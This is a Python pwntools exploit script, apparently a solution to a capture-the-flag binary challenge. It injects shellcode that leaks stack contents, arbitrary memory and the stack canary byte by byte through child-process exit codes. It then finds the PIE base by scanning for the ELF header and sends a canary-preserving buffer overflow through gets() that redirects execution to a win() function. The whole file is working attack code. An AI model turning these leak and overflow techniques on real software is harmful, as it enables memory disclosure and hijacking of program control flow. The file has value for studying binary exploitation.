#!/usr/bin/env python3

from pwn import *

context.clear(arch='amd64', os='linux')


ADDR = "10.113.0.1"
PORT = 10301
BINARY = "../../sc++-release/share/chal"

def leakstackbyte(offset: int) -> bytes:
    """Return shellcode that exits with low-8 bits = *(rsp+offset)."""
    sc = asm(
        f"""
        mov bl, byte ptr [rsp+{offset}]
        movzx edi, bl
        mov eax, 60
        syscall
        """
    )
    return sc


def leakmembyte(addr: int, off: int = 0) -> bytes:
    """Return shellcode that exits with low-8 bits = *(addr+off)."""
    sc = asm(
        f"""
        mov rsi, {addr + off}
        mov bl, byte ptr [rsi]
        movzx edi, bl
        mov eax, 60
        syscall
        """
    )
    return sc


def leakcanarybyte(i: int) -> bytes:
    """Return shellcode that exits with low-8 bits = fs:[0x28+i] (stack canary)."""
    sc = asm(
        f"""
        mov bl, byte ptr fs:[0x28+{i}]
        movzx edi, bl
        mov eax, 60
        syscall
        """
    )
    return sc


class Leaker:
    def __init__(self, io, log_level='info') -> None:
        context.log_level = log_level
        self.io = io
        self.io.recvuntil(b'write code > ', drop=False)

    def _sendcode(self, code: bytes) -> int:
        """Send one shellcode blob, return the child's WEXITSTATUS (0..255)."""
        self.io.send(code)
        # After child runs and exits, parent prints the exit status and asks to continue
        self.io.recvuntil(b'child exit ', drop=False)
        line = self.io.recvline().strip()  
        try:
            status = int(line)
        except Exception:
            log.failure(f'Unexpected exit line: {line!r}')
            raise
        self.io.recvuntil(b'continue > ', drop=False)
        # Keep the loop running unless caller decides to break
        self.io.send(b'Y')
        self.io.recvuntil(b'write code > ', drop=False)
        return status & 0xFF


    def leakstack(self, rsp_offset: int = 0) -> int:
        """Leak 8 bytes from [rsp + rsp_offset] by 8 child iterations (little-endian)."""
        b = []
        for i in range(8):
            status = self._sendcode(leakstackbyte(rsp_offset + i))
            b.append(status)
        val = 0
        for i, byte in enumerate(b):
            val |= (byte & 0xFF) << (8 * i)
        log.info(f'Leaked [rsp+{rsp_offset:#x}] qword: {val:#x}')
        return val

    def leakmem(self, addr: int, n: int) -> bytes:
        """Leak n bytes from arbitrary address by repeated child runs."""
        out = bytearray()
        for i in range(n):
            status = self._sendcode(leakmembyte(addr, i))
            out.append(status)
        log.debug(f'Leak {n} bytes @ {addr:#x}: {out.hex()}')
        return bytes(out)

    def leakcanary(self) -> int:
        """Leak 8-byte process stack canary from fs:[0x28]."""
        b = []
        for i in range(8):
            status = self._sendcode(leakcanarybyte(i))
            b.append(status)
        canary = 0
        for i, byte in enumerate(b):
            canary |= (byte & 0xFF) << (8 * i)
        log.success(f'Leaked canary: {canary:#018x}')
        return canary

    
    def find_pie_base(self, retaddr: int) -> int:
        """Scan down from retaddr page-aligned to find ELF header"""
        page = retaddr & ~0xFFF
        ELF_MAGIC = b"\x7fELF"
        for i in range(200):
            cand = page - i * 0x1000
            sig = self.leakmem(cand, 4)
            if sig == ELF_MAGIC:
                log.success(f'Found ELF base at {cand:#x}')
                return cand
        raise RuntimeError('ELF base not found within scan range')

    def break_to_gets(self):
        """Send 'N' at the next continue> prompt to reach gets()."""
        self.io.send(asm('xor edi, edi\nmov eax, 60\nsyscall'))
        self.io.recvuntil(b'child exit ', drop=False)
        self.io.recvline()
        self.io.recvuntil(b'continue > ', drop=False)
        self.io.send(b'N')
        self.io.recvuntil(b'gets > ', drop=False)

    def bof_to(self, target_addr: int, canary: int, pad_to_canary: int = 0x18):
        # buf (0x10) | padding (0x8) | canary (8) | saved RBP (8) | RET
        payload = b'A' * pad_to_canary
        payload += p64(canary)
        payload += b'B' * 8  # saved RBP filler
        payload += p64(target_addr)
        self.io.sendline(payload)

    def interactive(self):
        self.io.interactive()


def main():

    elf_path = BINARY
    elf = ELF(elf_path)
    win_off = elf.symbols.get('win')
    if win_off is None:
        log.error('Could not resolve symbol: win')
        return
    log.info(f'win() offset in PIE: {win_off:#x}')

    io = remote(ADDR, PORT)
    

    L = Leaker(io, log_level='info')

    # Leak the return address placed at [rsp]
    retaddr = L.leakstack(0)

    # Walk down to find ELF base by magic
    base = L.find_pie_base(retaddr)
    win_addr = base + win_off
    log.success(f'Computed win() address: {win_addr:#x}')

    # Leak the process stack canary via fs:[0x28]
    canary = L.leakcanary()

    # Break out of the loop to reach gets() and BOF to win
    L.break_to_gets()
    L.bof_to(win_addr, canary=canary, pad_to_canary=0x18)

    L.interactive()


if __name__ == '__main__':
    main()
